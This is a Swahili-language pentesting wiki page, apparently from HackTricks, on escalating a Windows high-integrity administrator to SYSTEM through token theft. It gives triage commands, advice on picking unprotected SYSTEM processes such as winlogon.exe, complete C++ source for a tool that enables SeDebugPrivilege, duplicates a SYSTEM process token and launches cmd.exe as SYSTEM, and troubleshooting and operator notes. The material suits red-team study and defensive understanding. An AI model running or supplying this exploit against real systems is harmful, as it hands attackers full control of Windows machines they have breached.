# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonate kutoka Juu hadi Mfumo

{{#include ../../banners/hacktricks-training.md}}

Ukurasa huu unahusu toleo la **mwongozo** la kutoka kwenye **mchakato wa msimamizi wenye Uadilifu wa Juu** hadi **`NT AUTHORITY\SYSTEM`** kwa **kufungua mchakato wa SYSTEM usiolindwa, kunakili tokeni yake na kuzindua mchakato mtoto kwa kutumia tokeni hiyo**.

Ikiwa una **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** pekee lakini **huwezi kufungua mchakato unaofaa wa SYSTEM**, njia ya **Potato / bomba lenye jina** kwa kawaida huwa ya kutegemewa zaidi:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

Ikiwa hutaki `SYSTEM` pekee bali pia **tokeni ya SYSTEM yenye ruhusa nyingi iwezekanavyo**, angalia pia:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Tathmini ya haraka

Kabla ya kujaribu kuiba tokeni, hakiki muktadha haraka:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Maelezo ya kiutendaji:

- Tokeni ya msimamizi yenye **Uadilifu wa Juu** kwa kawaida inatosha **kuwezesha `SeDebugPrivilege`** na kufungua michakato mingi ya SYSTEM isiyolindwa.
- **`CreateProcessWithTokenW` inahitaji `SeImpersonatePrivilege`** kwa mtumiaji anayeiita. Ikiwa API hiyo itashindwa kwa `1314`, tumia `CreateProcessAsUserW` baada ya kunakili tokeni msingi ya SYSTEM.
- Katika Windows za kisasa, **`lsass.exe` mara nyingi si lengo zuri** kwa sababu **ulinzi wa LSA / PPL** huzuia ufikiaji hata kwa wasimamizi walio na `SeDebugPrivilege`. Pendelea **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`**, au **`svchost.exe`** ya awali inayoendeshwa kama SYSTEM.
- Si kila mchakato wa SYSTEM una tokeni yenye manufaa sawa. Ukipata SYSTEM lakini ukaona ruhusa hazipo, jaribu mchakato mwingine wa SYSTEM badala ya kudhani mbinu hiyo haifanyi kazi.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>Chagua PID kwa uangalifu

Njia rahisi zaidi ya kufanya hili lifanye kazi kwa kutegemewa ni **kuchagua mchakato wa SYSTEM ambao DACL yake inaruhusu Wasimamizi kuuliza taarifa za mchakato na kunakili tokeni yake**.

Wanaofaa kujaribu kwanza:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- baadhi ya michakato ya awali ya `svchost.exe` inayoendeshwa kama SYSTEM

Epuka kwa chaguomsingi:

- `lsass.exe` kwenye mifumo ambayo **RunAsPPL / ulinzi wa LSA** umewashwa
- michakato iliyolindwa / nyeti kwa usalama inayorudisha `Access denied` hata baada ya kuwezesha `SeDebugPrivilege`

Unaweza kukagua michakato inayoweza kufaa pamoja na tokeni/ACL zake kwa kutumia **Process Explorer** au **Process Hacker** ukiwa umeziendesha kwa ruhusa za juu.

### <span class="translation-source-anchor" id="code"></span>Msimbo

Msimbo ufuatao umetoka kwenye [makala hii kuhusu tokeni za ufikiaji](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962). Unapokea **kitambulisho cha mchakato kama hoja** na kuanzisha ganda la amri **kama mtumiaji** wa mchakato huo.<sup>[[3]](#references)</sup>\
Unapoendesha katika mchakato wenye Uadilifu wa Juu, unaweza **kubainisha PID ya mchakato unaoendeshwa kama System** (kama vile `winlogon`, `wininit`) na kutekeleza `cmd.exe` kama SYSTEM.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Vidokezo muhimu kuhusu API / haki za ufikiaji

Mfano unatumia `MAXIMUM_ALLOWED`, lakini kwa shughuli halisi ni muhimu kukumbuka mahitaji ya chini zaidi:

- `OpenProcessToken()` inahitaji tu kwamba **handle ya mchakato** ilifunguliwa kwa kutumia **`PROCESS_QUERY_LIMITED_INFORMATION`**.
- Ili kutumia `CreateProcessWithTokenW()`, **handle ya tokeni msingi** lazima iwe na **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` lazima iunde **tokeni msingi** (`TokenPrimary`), si tokeni ya kuiga tu.
- Ikiwa tayari umeiga SYSTEM na `CreateProcessWithTokenW()` bado inashindwa kwa hitilafu ya `1314`, jaribu kutumia `CreateProcessAsUserW()` badala yake.

Hii inamaanisha kwamba **kufungua mchakato lengwa kwa `PROCESS_ALL_ACCESS` kwa kawaida si lazima na huleta kelele zaidi** kuliko kuomba tu haki zinazohitajika kuuliza tokeni.

## <span class="translation-source-anchor" id="error"></span>Hitilafu

Wakati mwingine unaweza kujaribu kuiga System na isifanye kazi, ikionyesha matokeo kama yafuatayo:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

Hii inamaanisha kwamba hata kama unaendesha katika kiwango cha Uadilifu wa Juu **huna ruhusa za kutosha** kwenye mchakato/tokeni lengwa.\
Hebu tuangalie ruhusa za sasa za Msimamizi kwenye michakato ya `svchost.exe` kwa kutumia **Process Explorer** (au unaweza pia kutumia **Process Hacker**):

1. Chagua mchakato wa `svchost.exe`
2. Bofya kulia --> Sifa
3. Ndani ya kichupo cha "Usalama", bofya kitufe cha "Ruhusa" kilicho chini kulia
4. Bofya "Ya Kina"
5. Chagua "Wasimamizi" kisha ubofye "Hariri"
6. Bofya "Onyesha ruhusa za kina"

![Code - Hitilafu: 6. Bofya "Onyesha ruhusa za kina"](<../../images/image (437).png>)

Picha iliyotangulia inaonyesha haki zote ambazo "Wasimamizi" wanazo kwenye mchakato uliochaguliwa (kama unavyoona kwa `svchost.exe`, wana haki za "Kuuliza" pekee)

Tazama haki ambazo "Wasimamizi" wanazo kwenye `winlogon.exe`:

![Code - Hitilafu: Tazama haki ambazo "Wasimamizi" wanazo kwenye winlogon.exe](<../../images/image (1102).png>)

Ndani ya mchakato huo, "Wasimamizi" wanaweza "Kusoma Kumbukumbu" na "Kusoma Ruhusa", jambo ambalo huenda linawaruhusu Wasimamizi kuiga tokeni inayotumiwa na mchakato huu.

### <span class="translation-source-anchor" id="common-failure-causes"></span>Sababu za kawaida za kushindwa

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: DACL ya mchakato inakuzuia, au lengwa **limelindwa/PPL**. Chagua mchakato mwingine wa SYSTEM.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: handle yako ya tokeni ilifunguliwa bila haki za kutosha, au DACL ya tokeni lengwa inazuia kunakiliwa.
- **`CreateProcessWithTokenW()` -> `1314`**: mpigaji kwa sasa hana **`SeImpersonatePrivilege`** iliyowezeshwa. Jaribu kuiwezesha kwanza au utumie `CreateProcessAsUserW()` pamoja na tokeni msingi iliyorudiwa.
- **`CreateProcessWithTokenW()` -> `1326`** baada ya hitilafu za awali: mara nyingi hii humaanisha tu kwamba hatua ya awali ya kurudia/kufanya uigaji wa tokeni ilishindwa, kwa hiyo hakuna tokeni msingi inayoweza kutumika kuzindua mchakato-tanzu.

## <span class="translation-source-anchor" id="operator-notes"></span>Maelezo kwa mwendeshaji

- Mbinu hii inafaa sana unapokuwa tayari **msimamizi wa ndani + uadilifu wa juu** na unataka tu njia ya haraka ya mkono ya kupata SYSTEM bila kuanzisha huduma au mnyororo wa kushurutisha kupitia bomba lenye jina.
- Katika mazingira yaliyoimarishwa ya Windows 11 / Server, **ulinzi wa LSA unazidi kuwa wa kawaida**, kwa hiyo utaratibu unaodhani kwamba `lsass.exe` inasomeka kila wakati si thabiti. **`winlogon.exe` / `wininit.exe` / `services.exe` kwa kawaida ni chaguo bora zaidi za kuanzia**.<sup>[[2]](#references)</sup>
- Ukiingia katika muktadha wa **akaunti ya huduma** badala ya eneo-kazi la msimamizi lenye ruhusa za juu, **familia ya Potato** kwa kawaida inafaa zaidi kuliko ukurasa huu.



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: Kutumia vibaya tokeni za Windows kuhatarisha Active Directory bila kugusa LSASS](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Kuelewa na Kutumia Vibaya Tokeni za Mchakato — Sehemu ya II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
